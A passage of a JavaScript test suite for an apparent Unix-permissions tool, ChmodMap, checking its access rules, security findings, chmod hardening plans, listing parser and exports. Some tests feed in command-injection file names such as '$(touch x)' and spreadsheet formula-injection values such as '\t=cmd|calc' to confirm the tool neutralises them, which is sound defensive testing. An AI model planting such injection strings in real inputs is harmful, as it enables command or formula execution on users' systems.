test('sticky directory deletion rules distinguish parent owner, child owner, root, and strangers', () => {
  const type = { objectType: 'directory' };
  for (const actor of engine.ACTORS) {
    equal(engine.evaluateAccess(0o777, actor, 'delete_child_entry', type).allowed, true, `open 0777 ${actor}`);
  }

  equal(engine.evaluateAccess(0o1777, 'root', 'delete_child_entry', type).allowed, true);
  equal(engine.evaluateAccess(0o1777, 'owner', 'delete_child_entry', type).allowed, true);
  equal(engine.evaluateAccess(0o1777, 'group_member', 'delete_child_entry', type).allowed, false);
  equal(engine.evaluateAccess(0o1777, 'other', 'delete_child_entry', type).allowed, false);
  equal(engine.evaluateAccess(0o1777, 'group_member', 'delete_child_entry', { ...type, childOwnedByActor: true }).allowed, true);
  equal(engine.evaluateAccess(0o1777, 'other', 'delete_child_entry', { ...type, childOwnedByActor: true }).allowed, true);
  match(engine.evaluateAccess(0o1777, 'other', 'delete_child_entry', type).reason, /sticky directory/);

  equal(engine.evaluateAccess(0o1750, 'group_member', 'delete_child_entry', type).allowed, false);
  equal(engine.evaluateAccess(0o1770, 'group_member', 'delete_child_entry', { ...type, childOwnedByActor: true }).allowed, true);
  equal(engine.evaluateAccess(0o070, 'owner', 'delete_child_entry', type).allowed, false);
  equal(engine.evaluateAccess(0o1070, 'group_member', 'delete_child_entry', { ...type, childOwnedByActor: false }).allowed, false);
  equal(engine.evaluateAccess(0o777, 'owner', 'delete_child_entry', { objectType: 'file' }).allowed, false);
});

test('access matrix returns four actors by four actions with reasons', () => {
  const matrix = engine.accessMatrix(0o1777, { objectType: 'directory' });
  equal(matrix.length, 4);
  deepEqual(matrix.map((row) => row.actor), ['root', 'owner', 'group_member', 'other']);
  for (const row of matrix) {
    for (const action of engine.ACTIONS) {
      ok(row.actions[action]);
      equal(typeof row.actions[action].allowed, 'boolean');
      ok(row.actions[action].reason.length > 0);
    }
  }
});

test('security auditor flags world-writable and 0777 danger but accepts protected sticky 1777', () => {
  const ids0777 = findingIds(0o777, { objectType: 'file', targetName: 'deploy.sh' });
  ok(ids0777.includes('world-writable'));
  ok(ids0777.includes('mode-0777'));

  const ids1777 = findingIds(0o1777, { objectType: 'directory', targetName: '/tmp' });
  equal(ids1777.includes('world-writable'), false);
  equal(ids1777.includes('mode-0777'), false);

  const plainStickyFile = findingIds(0o1777, { objectType: 'file', targetName: 'odd-file' });
  ok(plainStickyFile.includes('world-writable'));
});

test('security auditor flags writable SUID and SGID privilege escalation traps', () => {
  const suid = engine.analyzeSecurity(0o4777, { objectType: 'file', targetName: 'helper-binary' });
  const suidFinding = suid.find((finding) => finding.id === 'special-bit-writable');
  ok(suidFinding);
  equal(suidFinding.severity, 'critical');
  match(suidFinding.detail, /privilege-escalation/);

  const sgid = findingIds(0o2770, { objectType: 'file', targetName: 'group-helper' });
  ok(sgid.includes('special-bit-writable'));
  const hardenedSafe = findingIds(0o4755, { objectType: 'file', targetName: 'helper-binary' });
  equal(hardenedSafe.includes('special-bit-writable'), false);
});

test('security auditor enforces SSH private key and .ssh directory modes', () => {
  const openKey = findingIds(0o644, { objectType: 'file', targetName: 'id_ed25519' });
  ok(openKey.includes('ssh-private-key-mode'));
  const secureKey = findingIds(0o600, { objectType: 'file', targetName: 'id_ed25519' });
  equal(secureKey.includes('ssh-private-key-mode'), false);

  const openDir = findingIds(0o755, { objectType: 'directory', targetName: '.ssh' });
  ok(openDir.includes('ssh-directory-mode'));
  const secureDir = findingIds(0o700, { objectType: 'directory', targetName: '.ssh' });
  equal(secureDir.includes('ssh-directory-mode'), false);

  const publicKey = findingIds(0o644, { objectType: 'file', targetName: 'id_ed25519.pub' });
  equal(publicKey.includes('ssh-private-key-mode'), false);
});

test('security auditor finds directory read and execute traps per class', () => {
  const readTrap = findingIds(0o400, { objectType: 'directory', targetName: 'names-only' });
  ok(readTrap.includes('directory-r-without-x-user'));
  const traverseOnly = findingIds(0o100, { objectType: 'directory', targetName: 'blind-traverse' });
  ok(traverseOnly.includes('directory-x-without-r-user'));
  const groupTrap = findingIds(0o040, { objectType: 'directory', targetName: 'group-trap' });
  ok(groupTrap.includes('directory-r-without-x-group'));
  const healthy = findingIds(0o700, { objectType: 'directory', targetName: 'private-dir' });
  equal(healthy.includes('directory-r-without-x-user'), false);
  equal(healthy.includes('directory-x-without-r-user'), false);
});

test('one-click hardening produces exact minimal target modes', () => {
  const ssh = engine.hardeningPlan(0o644, { objectType: 'file', targetName: 'id_ed25519' });
  equal(ssh.changed, true);
  equal(ssh.hardenedMode, 0o600);
  match(ssh.commands.octal, /chmod 0600/);

  const tmp = engine.hardeningPlan(0o1777, { objectType: 'directory', targetName: '/tmp' });
  equal(tmp.changed, false);
  equal(tmp.hardenedMode, 0o1777);

  const deploy = engine.hardeningPlan(0o777, { objectType: 'file', targetName: 'deploy.sh' });
  equal(deploy.hardenedMode, 0o755);
  ok(deploy.actions.some((action) => action.id === 'remove-other-write'));

  const suid = engine.hardeningPlan(0o4777, { objectType: 'file', targetName: 'helper-binary' });
  equal(suid.hardenedMode, 0o4755);
  ok(suid.actions.some((action) => action.id === 'remove-special-writes'));

  const sshDir = engine.hardeningPlan(0o755, { objectType: 'directory', targetName: '.ssh' });
  equal(sshDir.hardenedMode, 0o700);

  const trappedDir = engine.hardeningPlan(0o644, { objectType: 'directory', targetName: 'trapped' });
  equal(trappedDir.hardenedMode, 0o755);
});

test('SSH private keys are judged by group and other access and never loosened', () => {
  const key = { objectType: 'file', targetName: 'id_ed25519' };
  for (const mode of [0o400, 0o600]) {
    deepEqual(findingIds(mode, key), []);
    const plan = engine.hardeningPlan(mode, key);
    equal(plan.changed, false);
    equal(plan.hardenedMode, mode);
  }
  equal(engine.hardeningPlan(0o444, key).hardenedMode, 0o400);
  equal(engine.hardeningPlan(0o640, key).hardenedMode, 0o600);
  ok(findingIds(0o440, key).includes('ssh-private-key-mode'));

  const dir = { objectType: 'directory', targetName: '/home/alice/.ssh' };
  deepEqual(findingIds(0o500, dir), []);
  equal(engine.hardeningPlan(0o500, dir).changed, false);
  equal(engine.analyzeSecurity(0o755, dir)[0].severity, 'warning');
  equal(engine.analyzeSecurity(0o775, dir)[0].severity, 'high');
});

test('world-writable temp directories get the sticky bit instead of losing shared writes', () => {
  for (const targetName of ['/tmp', '/tmp/', '/var/tmp', 'tmp', '/dev/shm']) {
    const options = { objectType: 'directory', targetName };
    const findings = engine.analyzeSecurity(0o777, options);
    deepEqual(findings.map((finding) => finding.id), ['temp-dir-missing-sticky'], targetName);
    equal(findings[0].severity, 'high');
    match(findings[0].remediation, /1777/);
    const plan = engine.hardeningPlan(0o777, options);
    equal(plan.hardenedMode, 0o1777, targetName);
    ok(plan.commands.octal.startsWith('chmod 1777 '), plan.commands.octal);
    deepEqual(findingIds(0o1777, options), []);
    equal(engine.hardeningPlan(0o1777, options).changed, false);
  }
  equal(engine.hardeningPlan(0o2777, { objectType: 'directory', targetName: '/tmp' }).hardenedMode, 0o3777);
  equal(engine.hardeningPlan(0o777, { objectType: 'directory', targetName: 'uploads' }).hardenedMode, 0o755);
  equal(engine.hardeningPlan(0o777, { objectType: 'file', targetName: 'tmp' }).hardenedMode, 0o755);
});

test('a setgid shared directory is not reported as a writable privileged binary', () => {
  const options = { objectType: 'directory', targetName: 'team' };
  deepEqual(findingIds(0o2775, options), []);
  equal(engine.hardeningPlan(0o2775, options).changed, false);
  ok(findingIds(0o2775, { objectType: 'file', targetName: 'team' }).includes('special-bit-writable'));
});

test('directory commands clear SUID and SGID explicitly for GNU chmod', () => {
  const dir = { objectType: 'directory' };
  const plain = engine.chmodCommands(0o755, 'shared', dir);
  equal(plain.octal, 'chmod 00755 shared');
  match(plain.symbolic, /,u-s,g-s shared$/);
  equal(engine.chmodCommands(0o2755, 'shared', dir).octal, 'chmod 02755 shared');
  equal(engine.chmodCommands(0o6755, 'shared', dir).octal, 'chmod 6755 shared');
  equal(engine.chmodCommands(0o755, 'shared', { ...dir, originalMode: 0o777 }).octal, 'chmod 0755 shared');
  equal(engine.chmodCommands(0o755, 'shared', { objectType: 'file' }).octal, 'chmod 0755 shared');
  equal(engine.hardeningPlan(0o2755, { ...dir, targetName: '.ssh' }).commands.octal, 'chmod 00700 .ssh');
  equal(engine.simulate({ mode: 0o755, ...dir, targetName: 'shared' }).commands.octal, 'chmod 00755 shared');
  match(engine.generateMarkdownBrief({ mode: 0o755, ...dir, targetName: 'shared' }), /chmod 00755 shared/);
  equal(engine.chmodCommands(0o600, '-R').octal, 'chmod 0600 ./-R');
});

test('hardening is stable and leaves no high or critical finding for every mode', () => {
  const targets = [['file', 'a.txt'], ['file', 'id_rsa'], ['directory', 'src'], ['directory', '/tmp'], ['directory', '.ssh']];
  const failures = [];
  for (const [objectType, targetName] of targets) {
    const options = { objectType, targetName, repairTraversal: false };
    for (let mode = 0; mode <= 0o7777; mode += 1) {
      const { hardenedMode } = engine.hardeningPlan(mode, options);
      const added = hardenedMode & ~mode;
      const severe = engine.analyzeSecurity(hardenedMode, options).some((finding) => /critical|high/.test(finding.severity));
      if (severe || engine.hardeningPlan(hardenedMode, options).changed || (added !== 0 && !(targetName === '/tmp' && added === 0o1000))) {
        failures.push(`${targetName} ${mode.toString(8)}`);
      }
    }
  }
  deepEqual(failures, []);
});

test('bulk audit ranks a multi-line ls -l paste with reasons and fix commands', () => {
  const listing = [
    'total 72',
    'drwxr-xr-x  5 alice staff  160 Dec 10 09:14 public',
    '-rw-rw-rw-  1 alice staff  930 Dec 10 09:14 team notes.txt',
    'drwxrwxrwx  2 alice staff   64 Dec 10 09:14 tmp',
    '-rw-r--r--  1 alice staff  411 Dec 10 09:14 id_ed25519',
    '-r--------  1 alice staff  411 Dec 10 09:14 id_rsa',
    '-rwxrwxrwx  1 alice staff 2048 Dec 10 09:14 deploy.sh',
    '-rwsrwxr-x  1 root  staff 8432 Dec 10 09:14 helper',
    '-rwsrwxrwx  1 root  staff 8432 Dec 10 09:14 worst',
    'drwx------  2 alice staff   64 Dec 10 09:14 .ssh',
    'drwxr-xr--  2 alice staff   64 Dec 10 09:14 listing-trap',
    'lrwxrwxrwx  1 alice staff    6 Dec 10 09:14 latest -> public',
    'crw-rw-rw-  1 root  wheel 3, 2 Dec 10 09:14 null',
    'hello world'
  ].join('\r\n');
  const audit = engine.auditLsListing(listing);
  deepEqual(audit.risks.map((risk) => [risk.rank, risk.severity, risk.command]), [
    [1, 'critical', 'chmod 4755 worst'],
    [2, 'critical', 'chmod 0755 deploy.sh'],
    [3, 'critical', 'chmod 4755 helper'],
    [4, 'high', "chmod 0664 'team notes.txt'"],
    [5, 'high', 'chmod 1777 tmp'],
    [6, 'high', 'chmod 0600 id_ed25519']
  ]);
  equal(audit.risks[0].findings.length, 3);
  ok(audit.risks.every((risk) => risk.findings.every((finding) => finding.detail.length > 20)));
  equal(audit.checkedCount, 10);
  equal(audit.safeCount, 4);
  deepEqual(audit.skipped.map((item) => item.line), [12, 13, 14]);
});

test('ls -l parser handles common formats, folders, and skips ambiguous quoting', () => {
  const only = (line) => engine.parseLsListing(line).entries[0];
  const formats = [
    '-rw-r--r--@ 1 alice staff 12 Jan  1  2025 a b.txt',
    '-rw-r--r--. 1 alice domain users 4.0K 2025-01-01 10:00 a b.txt',
    '-rw-r--r--+ 1 1000 1000 12 2025-01-01 10:00:00.000000000 +0000 a b.txt',
    '-rw-r--r-- 1 alice staff 12 Jan  1 10:00:00 2025 a b.txt',
    '-rw-r--r-- 1 alice staff 12 1 Jan 10:00 a b.txt',
    '-rw-r--r-- 1 12 Jan  1 10:00 a b.txt',
    '  131 8 -rw-r--r-- 1 alice staff 12 Jan  1 10:00 a b.txt'
  ];
  for (const line of formats) {
    equal(only(line)?.path, 'a b.txt', line);
    equal(only(line)?.mode, 0o644, line);
  }

  // Ambiguous quoted names are skipped instead of guessing, and literal * is preserved.
  equal(engine.parseLsListing("-rw-r--r-- 1 alice staff 12 Jan  1 10:00 'a b.txt'").skipped.length, 1);
  equal(engine.auditLsListing('-rwxrwxrwx 1 root root 10 Jan  1 10:00 release*').risks[0].command, "chmod 0755 'release*'");
  equal(engine.auditLsListing('drwxrwxrwx 2 root root 40 Jan  1 10:00 /dev//shm').risks[0].command, 'chmod 1777 /dev//shm');

  const recursive = engine.parseLsListing([
    '/:', 'total 8', 'drwxrwxrwx 9 root root 4096 Jan  1 10:00 tmp/', '',
    '/srv/my app:', 'total 4', 'drwxrwxrwx 2 root root 4096 Jan  1 10:00 .',
    'drwxr-xr-x 2 root root 4096 Jan  1 10:00 ..',
    '-rwxrwxrwx 1 root root 10 Jan  1 10:00 run.sh'
  ].join('\n'));
  deepEqual(recursive.entries.map((entry) => entry.path), ['/tmp', '/srv/my app', '/srv/my app/run.sh']);
  equal(recursive.skipped.length, 1);
  equal(engine.auditLsListing('drwxrwxrwx 9 root root 4096 Jan  1 10:00 .').risks.length, 0);
  equal(engine.auditLsListing('drwxrwxrwx 9 root root 4096 Jan  1 10:00 .').skipped.length, 1);
  const deepKey = `/srv/${'folder/'.repeat(60)}id_rsa`;
  equal(engine.auditLsListing(`-rw-r--r-- 1 a b 1 Jan  1 10:00 ${deepKey}`).risks[0].command, `chmod 0600 ${deepKey}`);
});

test('recursive listings count each folder once', () => {
  const row = (perms, name) => `${perms} 2 a b 64 Jan  1 10:00 ${name}`;
  const inside = ['total 0', row('drwxrwxrwx', '.'), row('drwxr-xr-x', '..'), row('-rw-r--r--', 'f')];
  const gnu = ['/x:', 'total 0', row('drwxr-xr-x', '.'), row('drwxrwxrwx', 'sub'), '', '/x/sub:', ...inside];
  const mac = ['total 0', row('drwxr-xr-x', '.'), row('drwxrwxrwx', 'sub'), '', './sub:', ...inside];
  for (const [lines, checked] of [[gnu, 3], [mac, 2]]) {
    const audit = engine.auditLsListing(lines.join('\n'));
    equal(audit.risks.length, 1);
    equal(audit.checkedCount, checked);
  }
});

test('bulk audit quotes hostile names and never adds execute bits or throws on junk', () => {
  const command = (name, perms = '-rw-rw-rw-') => engine.auditLsListing(`${perms} 1 a b 1 Jan  1 10:00 ${name}`).risks[0]?.command;
  equal(command('$(touch x)'), "chmod 0664 '$(touch x)'");
  equal(command('a; b'), "chmod 0664 'a; b'");
  equal(command("it's"), "chmod 0664 'it'\\''s'");
  equal(command('-R'), 'chmod 0664 ./-R');
  equal(command('odd', 'drwxr--rw-'), 'chmod 0744 odd');
  equal(command("'a'$'\\n''b'"), undefined);
  equal(command('a\u001b[2Jb'), undefined);
  for (const junk of ['', '\n\n', 'total 0', '-rwxrwxrwx', '-rwxrwxrws 1 a b 1 Jan  1 10:00 f', ':', 'x:\ntotal 3']) {
    equal(engine.auditLsListing(junk).riskyCount, 0, junk);
  }
  throws(() => engine.auditLsListing(null));
  throws(() => engine.auditLsListing('x'.repeat(500001)));
});

test('restore file picker has one visible named keyboard control', () => {
  const html = readProjectFile('index.html');
  const inputMatch = html.match(/<input\b[^>]*\bid="restoreFileInput"[^>]*>/);
  ok(inputMatch);
  const inputTag = inputMatch[0];
  ok(/\shidden[\s=>]/.test(inputTag));
  ok(inputTag.includes('tabindex="-1"'));
  ok(inputTag.includes('aria-hidden="true"'));
  equal(inputTag.includes('visually-hidden'), false);

  const buttonMatch = html.match(/<button\b[^>]*\bid="restoreFileButton"[^>]*>Choose JSON file<\/button>/);
  ok(buttonMatch);
  ok(html.indexOf('id="restoreFileButton"') < html.indexOf('id="restoreFileInput"'));
});

test('umask controls use group semantics, stateful names, and keyboard focus restoration', () => {
  const app = readProjectFile('src/app.js');
  const css = readProjectFile('styles.css');
  equal((app.match(/<svg[^>]*role="img"/g) || []).length, 0);
  equal((app.match(/<svg[^>]*role="group"/g) || []).length, 2);
  ok(app.includes('aria-label="umask bit '));
  ok(app.includes("' is ' + bit + '; activate to '"));
  ok(app.includes('<rect class="umask-focus-ring"'));
  ok(css.includes('.umask-bit rect.umask-focus-ring'));
  ok(css.includes('.umask-bit:focus-visible rect.umask-focus-ring'));
  ok(css.includes('stroke: var(--accent);'));
  ok(app.includes("active.closest('[data-umask-bit]')"));
  ok(app.includes("active.closest('[data-preset-id]')"));
  ok(app.includes('findControlByAttribute(elements.umaskDiagram, \'data-umask-bit\', snapshot.value)'));
  ok(app.includes('findControlByAttribute(elements.presetList, \'data-preset-id\', snapshot.value)'));

  const renderAll = app.slice(app.indexOf('function renderAll(options)'), app.indexOf('function updateModeFromBit'));
  const captureIndex = renderAll.indexOf('const focusSnapshot = captureFocusSnapshot();');
  const restoreIndex = renderAll.indexOf('restoreFocusSnapshot(focusSnapshot);');
  ok(captureIndex !== -1);
  ok(restoreIndex !== -1);
  ok(captureIndex < renderAll.indexOf('renderPresetList();'));
  ok(restoreIndex > renderAll.indexOf('renderFindings(simulation);'));
  ok(restoreIndex < renderAll.indexOf('if (settings.message)'));
});

test('light theme foreground tokens keep WCAG AA contrast in audited states', () => {
  const css = readProjectFile('styles.css');
  const lightMatch = css.match(/\[data-theme="light"\]\s*\{([\s\S]*?)\n\}/);
  ok(lightMatch);
  const lightBlock = lightMatch[1];
  function token(name) {
    const found = lightBlock.match(new RegExp('--' + name + ':\\s*(#[0-9a-f]{6})', 'i'));
    ok(found, `--${name} missing`);
    return found[1].toLowerCase();
  }

  const surface = token('surface');
  const surfaceInset = token('surface-inset');
  const accent = token('accent');
  const muted = token('muted');
  const subtle = token('subtle');
  const allow = token('allow');
  const deny = token('deny');
  const danger = token('danger');
  const dangerSoft = token('danger-soft');

  const ratios = {
    'muted on surface': contrastRatioHex(muted, surface),
    'muted on inset': contrastRatioHex(muted, surfaceInset),
    'subtle on surface': contrastRatioHex(subtle, surface),
    'subtle on inset': contrastRatioHex(subtle, surfaceInset),
    'selected bit caption': contrastRatioRgb(hexToRgb(muted), blendHexColors(accent, surfaceInset, 0.18)),
    'allowed pill on surface': contrastRatioRgb(hexToRgb(allow), blendHexColors(allow, surface, 0.18)),
    'allowed pill on inset': contrastRatioRgb(hexToRgb(allow), blendHexColors(allow, surfaceInset, 0.18)),
    'denied pill on surface': contrastRatioRgb(hexToRgb(deny), blendHexColors(deny, surface, 0.18)),
    'denied pill on inset': contrastRatioRgb(hexToRgb(deny), blendHexColors(deny, surfaceInset, 0.18)),
    'critical severity token': contrastRatioHex(danger, dangerSoft)
  };
  for (const [label, ratio] of Object.entries(ratios)) {
    ok(ratio >= 4.5, `${label} contrast ${ratio.toFixed(2)}:1`);
  }
});

test('focus indicator uses the solid accent color with non-text contrast in both themes', () => {
  const css = readProjectFile('styles.css');
  function themeBlock(selector) {
    const found = css.match(new RegExp(selector.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + '\\s*\\{([\\s\\S]*?)\\n\\}'));
    ok(found, `${selector} block missing`);
    return found[1];
  }
  function token(block, name) {
    const found = block.match(new RegExp('--' + name + ':\\s*(#[0-9a-f]{6})', 'i'));
    ok(found, `--${name} missing`);
    return found[1].toLowerCase();
  }

  const themes = [
    ['dark', themeBlock(':root')],
    ['light', themeBlock('[data-theme="light"]')]
  ];
  for (const [name, block] of themes) {
    const ring = block.match(/--focus-ring:\s*([^;]+);/);
    ok(ring, `${name} focus ring missing`);
    equal(ring[1].trim(), '0 0 0 3px var(--accent)');
    const accent = token(block, 'accent');
    for (const surfaceName of ['bg', 'bg-soft', 'surface', 'surface-strong', 'surface-inset']) {
      const ratio = contrastRatioHex(accent, token(block, surfaceName));
      ok(ratio >= 3, `${name} focus accent on ${surfaceName} contrast ${ratio.toFixed(2)}:1`);
    }
  }
});

test('bulk audit panel is wired, escaped, and kept out of saved workspaces', () => {
  const html = readProjectFile('index.html');
  const app = readProjectFile('src/app.js');
  const ids = new Set(Array.from(html.matchAll(/ id="([^"]+)"/g), (found) => found[1]));
  for (const [, id] of app.matchAll(/byId\('([^']+)'\)/g)) ok(ids.has(id), `${id} missing from index.html`);
  ok(app.includes('engine.auditLsListing(text)'));
  ok(app.includes('escapeHtml(risk.path)'));
  ok(app.includes('escapeHtml(risk.command)'));
  ok(app.includes('escapeHtml(item.text)'));
  equal(Object.keys(engine.exportWorkspace({})).some((key) => /audit|listing/i.test(key)), false);
});

test('all six starter presets match the specified security scenarios', () => {
  equal(engine.STARTER_PRESETS.length, 6);
  const expected = [
    ['ssh-private-key', 0o644, 'file', 'id_ed25519', 0o600],
    ['shared-tmp-sticky', 0o1777, 'directory', '/tmp', 0o777],
    ['world-writable-deploy', 0o777, 'file', 'deploy.sh', 0o755],
    ['suid-writable-trap', 0o4777, 'file', 'helper-binary', 0o4755],
    ['owner-precedence-gotcha', 0o070, 'file', 'team-data.txt', 0o770],
    ['team-umask-0027', 0o640, 'file', 'team-notes.txt', 0o750]
  ];
  for (const [id, mode, objectType, targetName, compareMode] of expected) {
    const preset = engine.presetById(id);
    ok(preset, id);
    equal(preset.mode, mode, id);
    equal(preset.objectType, objectType, id);
    equal(preset.targetName, targetName, id);
    equal(preset.compareMode, compareMode, id);
    equal(typeof preset.summary, 'string');
    ok(preset.summary.length > 20);
  }
  equal(engine.presetById('missing'), null);
});

test('team umask preset demonstrates the documented creation result', () => {
  const preset = engine.presetById('team-umask-0027');
  const creation = engine.umaskCreation(preset.umask);
  equal(creation.fileMode, preset.mode);
  equal(creation.fileModeOctal, '0640');
  equal(creation.directoryModeOctal, '0750');
});

test('CSV export includes bit breakdown, actor matrix, findings, and formula-injection neutralization', () => {
  equal(engine.csvEscape('=1+1'), "'=1+1");
  equal(engine.csvEscape('+cmd'), "'+cmd");
  equal(engine.csvEscape('-rw-r--r--'), "'-rw-r--r--");
  equal(engine.csvEscape('@mention'), "'@mention");
  equal(engine.csvEscape('  =sum(1)'), "'  =sum(1)");
  equal(engine.csvEscape('plain'), 'plain');
  equal(engine.csvEscape('a,b'), '"a,b"');
  equal(engine.csvEscape('say "hi"'), '"say ""hi"""');

  const csv = engine.generateCsvReport({
    mode: 0o4777,
    objectType: 'file',
    targetName: '=HYPERLINK evil',
    umask: 0o027
  });
  const lines = csv.trim().split('\n');
  equal(lines.filter((line) => line.startsWith('bit,')).length, 12);
  equal(lines.filter((line) => line.startsWith('access,')).length - 1, 16);
  ok(lines.some((line) => line.startsWith('finding,critical,special-bit-writable')));
  ok(csv.includes("'=HYPERLINK evil"));
  ok(csv.includes('mode_octal,4777'));
  ok(csv.includes('file_create,0640'));
  ok(csv.includes('directory_create,0750'));
  match(csv, /umask uses bitwise|bitwise-AND/);
});

test('CSV export neutralizes all seven OWASP formula triggers including tab, CR, and LF', () => {
  equal(engine.csvEscape('\tHello'), "'\tHello");
  equal(engine.csvEscape('\rHello'), "\"'\rHello\"");
  equal(engine.csvEscape('\nHello'), "\"'\nHello\"");
  equal(engine.csvEscape('=1+1'), "'=1+1");
  equal(engine.csvEscape('+cmd'), "'+cmd");
  equal(engine.csvEscape('-cmd'), "'-cmd");
  equal(engine.csvEscape('@mention'), "'@mention");
  equal(engine.csvEscape('  \t=sum(1)'), "'  \t=sum(1)");

  const csv = engine.generateCsvReport({
    mode: 0o644,
    objectType: 'file',
    targetName: '\t=cmd|calc',
    umask: 0o022
  });
  ok(csv.includes("'\t=cmd|calc"), 'workspace CSV export must neutralize a tab-first target name');

  const csvCr = engine.generateCsvReport({
    mode: 0o644,
    objectType: 'file',
    targetName: '\r+evil',
    umask: 0o022
  });
  ok(csvCr.includes("\"'\r+evil\""), 'workspace CSV export must neutralize a CR-first target name');

  const csvLf = engine.generateCsvReport({
    mode: 0o644,
    objectType: 'file',
    targetName: '\n-evil',
    umask: 0o022
  });
  ok(csvLf.includes("\"'\n-evil\""), 'workspace CSV export must neutralize an LF-first target name');
});

test('Markdown brief contains exact mode, umask, access, command, and finding sections', () => {
  const markdown = engine.generateMarkdownBrief({
    mode: 0o070,
    objectType: 'file',
    targetName: 'team-data.txt',
    umask: 0o027
  });
  match(markdown, /# ChmodMap permissions brief/);
  match(markdown, /Octal: `0070`/);
  match(markdown, /ls field: `----rwx---`/);
  match(markdown, /0o666 & ~0027 = 0640/);
  match(markdown, /0o777 & ~0027 = 0750/);
  match(markdown, /chmod 0070 team-data\.txt/);
  match(markdown, /\| owner \| denied \| denied \| denied \| denied \|/);
  match(markdown, /\| group member \| allowed \| allowed \| allowed \| denied \|/);
  match(markdown, /bitwise AND-NOT, never arithmetic subtraction/);
});

test('Markdown brief neutralizes backticks and newlines in target names', () => {
  const benign = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: 'notes.txt',
    umask: 0o022
  });
  match(benign, /^- Target: `notes\.txt`$/m);
  match(benign, /^`chmod 0644 notes\.txt`$/m);

  const hostile = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: 'ev`il`\r\n- injected\n## forged',
    umask: 0o022
  });
  equal(hostile.includes('\r'), false);
  const hostileLines = hostile.split('\n');
  const benignLines = benign.split('\n');
  equal(hostileLines.length, benignLines.length);
  equal(hostileLines.some((line) => line.startsWith('## forged') || line === '- injected'), false);
  ok(hostile.includes('- Target: ``ev`il` - injected ## forged``'));
  ok(hostile.includes("``chmod 0644 'ev`il` - injected ## forged'``"));

  const leadingTick = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: '`tick',
    umask: 0o022
  });
  ok(leadingTick.includes('- Target: `` `tick ``'));
});

test('workspace export and restore round-trip canonical validated JSON', () => {
  const input = {
    mode: 0o4755,
    objectType: 'directory',
    umask: 0o027,
    symbolic: 'u+rwx',
    targetName: 'team space',
    childOwnedByActor: true,
    theme: 'dark',
    presetId: 'shared-tmp-sticky'
  };
  const exported = engine.exportWorkspace(input);
  deepEqual(exported, {
    version: 1,
    mode: '4755',
    objectType: 'directory',
    umask: '0027',
    symbolic: 'u+rwx',
    targetName: 'team space',
    childOwnedByActor: true,
    theme: 'dark',
    presetId: 'shared-tmp-sticky'
  });
  const serialized = engine.serializeWorkspace(input);
  const restored = engine.restoreWorkspace(serialized);
  deepEqual(restored, exported);
  deepEqual(engine.restoreWorkspace(JSON.parse(serialized)), exported);
});

test('workspace restore strictly rejects malformed schema, values, and JSON', () => {
  const base = engine.exportWorkspace({
    mode: 0o644,
    objectType: 'file',
    umask: 0o022,
    symbolic: '',
    targetName: 'demo',
    childOwnedByActor: false,
    theme: 'light',
    presetId: null
  });

  const mutants = [
    { ...base, extra: true },
    { ...base, version: 2 },
    { ...base, version: '1' },
    { ...base, mode: '8888' },
    { ...base, mode: 755.5 },
    { ...base, objectType: 'socket' },
    { ...base, umask: '1777' },
    { ...base, symbolic: 'u=g' },
    { ...base, targetName: 42 },
    { ...base, childOwnedByActor: 'yes' },
    { ...base, theme: 'system' },
    { ...base, presetId: 'not-a-preset' }
  ];
  for (const mutant of mutants) {
    throws(() => engine.restoreWorkspace(mutant), undefined, JSON.stringify(mutant));
  }

  const missingKey = { ...base };
  delete missingKey.theme;
  throws(() => engine.restoreWorkspace(missingKey));
  throws(() => engine.restoreWorkspace('{not json'));
  throws(() => engine.restoreWorkspace(null));
  throws(() => engine.restoreWorkspace([]));
  throws(() => engine.restoreWorkspace('null'));
});

test('engine also attaches as a browser global without requiring a DOM', () => {
  const source = readProjectFile('src/chmod_engine.js');
  const sandbox = {};
  vm.runInNewContext(source, sandbox, { filename: 'chmod_engine.js' });
  ok(sandbox.ChmodMapEngine);
  equal(sandbox.ChmodMapEngine.formatOctal(0o755), '0755');
  equal(sandbox.ChmodMapEngine.modeToLsString(0o1777, 'directory'), 'drwxrwxrwt');
});

test('project is zero dependency and contains required offline files', () => {
  const requiredFiles = [
    'index.html',
    'styles.css',
    'src/chmod_engine.js',
    'src/acl_engine.js',
    'src/app.js',
    'sw.js',
    'manifest.webmanifest',
    'icon.svg',
    'README.md',
    'package.json',
    'LICENSE',
    'DEVPOST_SUBMISSION_PACK.md',
    'tests/chmodmap.test.mjs'
  ];
  for (const file of requiredFiles) {
    ok(existsSync(projectFile(file)), `${file} missing`);
  }

  const packageJson = JSON.parse(readProjectFile('package.json'));
  deepEqual(packageJson.dependencies, {});
  deepEqual(packageJson.devDependencies, {});
  equal(packageJson.scripts.test, 'node --test tests/chmodmap.test.mjs');
  match(packageJson.scripts.check, /node --check src\/chmod_engine\.js/);
  match(packageJson.scripts.check, /node --check src\/app\.js/);
  match(packageJson.scripts.check, /node --check sw\.js/);
  match(packageJson.scripts.check, /node --check tests\/chmodmap\.test\.mjs/);
  equal(existsSync(projectFile('node_modules')), false);
  equal(existsSync(projectFile('package-lock.json')), false);
});

test('runtime files contain no external runtime URLs or machine-specific hardcoded paths', () => {
  const runtimeFiles = [
    'index.html',
    'styles.css',
    'src/chmod_engine.js',
    'src/acl_engine.js',
    'src/app.js',
    'sw.js',
    'manifest.webmanifest'
  ];
  for (const file of runtimeFiles) {
    const content = readProjectFile(file);
    equal(/https?:\/\//.test(content), false, `${file} contains an external URL`);
    const homePrefix = ['', 'Users', ''].join('/');
    equal(content.includes(homePrefix), false, `${file} contains a machine-specific path`);
  }

  const icon = readProjectFile('icon.svg');
  const iconUrls = icon.match(/https?:\/\//g) || [];
  equal(iconUrls.length, 1);
  ok(icon.includes('xmlns="http://www.w3.org/2000/svg"'));
  const iconHomePrefix = ['', 'Users', ''].join('/');
  equal(icon.includes(iconHomePrefix), false);
});

test('HTML, CSS, app, manifest, and service worker expose required offline UI behavior', () => {
  const html = readProjectFile('index.html');
  const css = readProjectFile('styles.css');
  const app = readProjectFile('src/app.js');
  const sw = readProjectFile('sw.js');
  const manifest = JSON.parse(readProjectFile('manifest.webmanifest'));

  ok(html.includes('aria-live="polite"'));
  ok(html.includes('id="umaskDiagram"'));
  ok(html.includes('data-bit-key="suid"'));
  ok(html.includes('data-bit-key="sgid"'));
  ok(html.includes('data-bit-key="sticky"'));
  ok(html.includes('id="accessMatrixBody"'));
  ok(html.includes('id="restoreText"'));
